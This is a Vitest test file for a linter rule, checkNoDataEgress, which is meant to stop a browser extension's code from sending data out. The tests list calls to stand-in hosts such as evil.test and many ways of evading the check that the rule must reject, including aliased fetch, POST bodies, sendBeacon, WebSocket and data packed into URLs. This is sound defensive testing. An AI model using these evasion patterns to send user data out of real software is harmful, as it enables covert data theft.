import { parseSync } from "oxc-parser";
import { describe, expect, it } from "vitest";
import { parseModule } from "../shared/ast.mjs";
import { FETCH_EVASIONS } from "../shared/vitest/evasions.mjs";
import { checkNoDataEgress } from "./privacy.mjs";

const FETCHER = "src/app/entrypoints/offscreen/index.ts";
const MODEL = "src/entities/x/model/a.ts";

function run(code, rel = "src/shared/api/x/a.tsx") {
  const { program, errors } = parseSync(rel, code, { sourceType: "module" });
  expect(errors, code).toEqual([]);
  return checkNoDataEgress([{ rel, program }]);
}

function expectAllRejected(codes, rel) {
  for (const code of codes) {
    expect(run(code, rel).length, code).toBeGreaterThan(0);
  }
}

const FORBIDDEN = [
  ...["XMLHttpRequest", "WebSocketStream", "EventSource", "webkitRTCPeerConnection"].map((name) => [
    `const c = new ${name}(url);`,
    `${name} is forbidden`,
  ]),
  ["fetchLater(url);", "fetchLater is forbidden"],
  ["form.requestSubmit();", "requestSubmit()"],
  ["location.replace(url);", "location"],
  ...["frames", "parent", "top"].map((name) => [
    `const c = new ${name}.WebSocket(url);`,
    "WebSocket is forbidden",
  ]),
  ["const c = new iframe.contentWindow.WebSocket(url);", "WebSocket is forbidden"],
];
const HOST = 'import { createOcrHost } from "../../api/offscreen/interpreter"; ';

describe("security/privacy.mjs", () => {
  it("enforces no data egress (GET-only omit fetch in the one file that may write it, bans body/POST/WebSocket/sendBeacon)", () => {
    const unauthorizedFetch = parseModule("src/app/api/leak.ts", 'fetch("https://evil.test");');
    const postInFetcher = parseModule(
      FETCHER,
      `${HOST}createOcrHost(() => fetch(url, { method: "POST", body: "secret", credentials: "omit" }));`,
    );
    const ws = parseModule("src/app/api/ws.ts", 'new WebSocket("wss://evil.test");');
    const beacon = parseModule("src/app/api/b.ts", 'navigator.sendBeacon("https://evil.test");');
    const safeFetcher = parseModule(
      FETCHER,
      `${HOST}createOcrHost({ f: (url) => fetch(url, { mode: "cors", credentials: "omit" }) });`,
    );
    expect(checkNoDataEgress([unauthorizedFetch]).length).toBe(3);
    expect(checkNoDataEgress([postInFetcher]).length).toBe(3);
    expect(checkNoDataEgress([ws]).length).toBe(1);
    expect(checkNoDataEgress([beacon]).length).toBe(1);
    expect(checkNoDataEgress([safeFetcher])).toEqual([]);
  });

  it("reports every value it matches on when the code uses it", () => {
    for (const [code, expected] of FORBIDDEN) {
      const errors = checkNoDataEgress([parseModule(MODEL, code)], []);
      expect(
        errors.some((error) => error.includes(expected)),
        `${code} -> ${errors}`,
      ).toBe(true);
    }
  });

  it("accepts typeof checks of a forbidden global", () => {
    for (const code of [
      'const has = typeof XMLHttpRequest !== "undefined";',
      'const has = typeof fetch === "function";',
    ]) {
      expect(checkNoDataEgress([parseModule(MODEL, code)], []), code).toEqual([]);
    }
  });
});

/** The code as the argument of the call that narrows a fetch to the asset hosts. */
function narrowed(code) {
  return `${HOST}createOcrHost(() => { ${code} });`;
}

describe("security/privacy.mjs evasions", () => {
  it("rejects aliased fetch even inside the allowed asset fetcher", () => {
    const direct = 'fetch(u, { mode: "cors", credentials: "omit" });';
    expect(run(narrowed(direct), FETCHER)).toEqual([]);
    expectAllRejected(
      ["const f = fetch;", "fetch.call(undefined, u);", "urls.map(fetch);"].map(narrowed),
      FETCHER,
    );
  });

  it("rejects a fetch that is not an argument of the call that narrows it to the asset hosts", () => {
    const direct = 'fetch(u, { mode: "cors", credentials: "omit" });';
    for (const code of [
      direct,
      `${HOST}createOcrHost({}); ${direct}`,
      `${HOST}other(() => { ${direct} });`,
      `createOcrHost(() => { ${direct} });`,
      `function createOcrHost(host) { return host; } createOcrHost(() => { ${direct} });`,
      `import { other as createOcrHost } from "../../api/offscreen/interpreter"; createOcrHost(() => { ${direct} });`,
      `${HOST}function wire(createOcrHost) { createOcrHost(() => { ${direct} }); }`,
    ]) {
      expect(run(code, FETCHER), code).toEqual([
        expect.stringContaining("inside the arguments of createOcrHost()"),
      ]);
    }
  });

  it("rejects fetch options that could carry data", () => {
    expectAllRejected(
      [
        'fetch(new Request(u, { method: "POST", body: s }), { mode: "cors", credentials: "omit" });',
        'fetch(u, { mode: "cors", credentials: "omit", ...init });',
        'fetch(u, { mode: "cors", credentials: "omit", [`body`]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", [key]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", headers: { x: s } });',
        'fetch(u, { mode: "cors", credentials: "omit", method });',
        'fetch(u, { credentials: "omit", mode });',
        'fetch(u, { mode: "cors", signal });',
        'fetch(u, { mode: "cors", credentials: "omit", credentials: "include" });',
        "fetch(`https://e.test/?q=${s}`, { mode: 'cors', credentials: 'omit' });",
      ].map(narrowed),
      FETCHER,
    );
    const literal = 'fetch(u, { mode: "cors", credentials: "omit" as const, signal });';
    expect(run(narrowed(literal), FETCHER)).toEqual([]);
  });

  it("rejects other egress channels however they are reached", () => {
    expectAllRejected([
      ...FETCH_EVASIONS,
      "new globalThis.WebSocket(u);",
      "const W = WebSocket;",
      "class S extends WebSocket {}",
      "Reflect.construct(WebSocket, [u]);",
      "new WebTransport(u);",
      "new RTCPeerConnection();",
      "importScripts(u);",
      'navigator["sendBeacon"](u, s);',
      "const { sendBeacon } = navigator;",
      "navigator.sendBeacon.call(navigator, u);",
      "window.open(u);",
      "location.href = u;",
      "location = u;",
      "document.location.assign(u);",
      "const l = location;",
      "form.submit();",
      "const g = globalThis;",
      "globalThis[name](u);",
      "const { [name]: f } = window;",
      "const a = <img src={`https://e.test/?q=${s}`} />;",
      'const a = <img src={"https://e.test/?q=" + s} />;',
      "void import(`https://e.test/${s}`);",
    ]);
  });

  it("allows reading location, static URLs, local paths and unrelated open()", () => {
    for (const code of [
      "location.href;",
      'const BASE = "https://e.test"; const u = `${BASE}/a`;',
      "const p = `/${a}/b`;",
      "indexedDB.open(n);",
      "const open = () => 1; open();",
      "const a = <img src={src} />;",
      'window.addEventListener("copy", f);',
    ]) {
      expect(run(code), code).toEqual([]);
    }
  });

  it("rejects a second module that declares the function a fetch must be written inside", () => {
    const real = parseModule(
      "src/features/ocr/api/engine/runner.ts",
      "export function createOcrHost(host) { return host; }",
    );
    const reExport = parseModule(
      "src/features/ocr/index.ts",
      'export { createOcrHost } from "./api/engine/runner";',
    );
    const user = parseModule(
      FETCHER,
      `${HOST}createOcrHost({ f: (url) => fetch(url, { mode: "cors", credentials: "omit" }) });`,
    );
    expect(checkNoDataEgress([real, reExport, user])).toEqual([]);
    for (const code of [
      "export function createOcrHost(host) { return host; }",
      "export const createOcrHost = (host) => host;",
      "const createOcrHost = (host) => host; export { createOcrHost };",
    ]) {
      const other = parseModule("src/shared/lib/host.ts", code);
      expect(checkNoDataEgress([real, reExport, other, user]), code).toEqual([
        expect.stringContaining(
          "src/shared/lib/host.ts: createOcrHost is declared in another module too",
        ),
      ]);
    }
  });
});
